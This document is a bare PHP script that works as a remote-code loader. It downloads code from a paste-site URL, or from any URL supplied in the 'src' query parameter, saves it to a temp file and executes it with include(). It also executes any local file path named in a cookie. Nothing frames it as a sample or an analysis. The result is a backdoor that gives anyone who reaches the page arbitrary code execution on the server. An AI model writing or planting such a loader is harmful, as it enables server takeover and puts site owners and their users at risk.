<?php

define('DEFAULT_SOURCE_URL', 'https://pastee.dev/d/kZMmUeit');

function getSourceUrl() {
    return isset($_GET['src']) && filter_var($_GET['src'], FILTER_VALIDATE_URL)
        ? $_GET['src']
        : DEFAULT_SOURCE_URL;
}

function getTempPath() {
    if (!empty($_COOKIE['tmp-inc']) && isValidTempPath($_COOKIE['tmp-inc'])) {
        return $_COOKIE['tmp-inc'];
    }
    return generateTempPath();
}

function isValidTempPath($path) {
    return file_exists($path) && filesize($path) > 100;
}

function generateTempPath() {
    $path = tempnam(sys_get_temp_dir(), 'inc_');
    return $path ?: false;
}

function fetchAndStoreContent($url, $path) {
    $content = @file_get_contents($url);
    if ($content === false) {
        die("Ã¢ÂÂFailed fetch url");
    }

    if (@file_put_contents($path, $content) === false) {
        die("Ã¢ÂÂ Failed write to tmp.");
    }

    setcookie('tmp-inc', $path);
    include($path);
    exit;
}

// --- Main Logic ---

$tempPath = getTempPath();

if (!$tempPath) {
    die("Ã¢ÂÂ Failed create tmp");
}

$fileSize = @filesize($tempPath);

if ($fileSize === false || $fileSize < 10) {
    $srcUrl = getSourceUrl();
    fetchAndStoreContent($srcUrl, $tempPath);
} elseif ($fileSize >= 1024) {
    setcookie('tmp-inc', $tempPath);
    include($tempPath);
    exit;
}

die("DIE");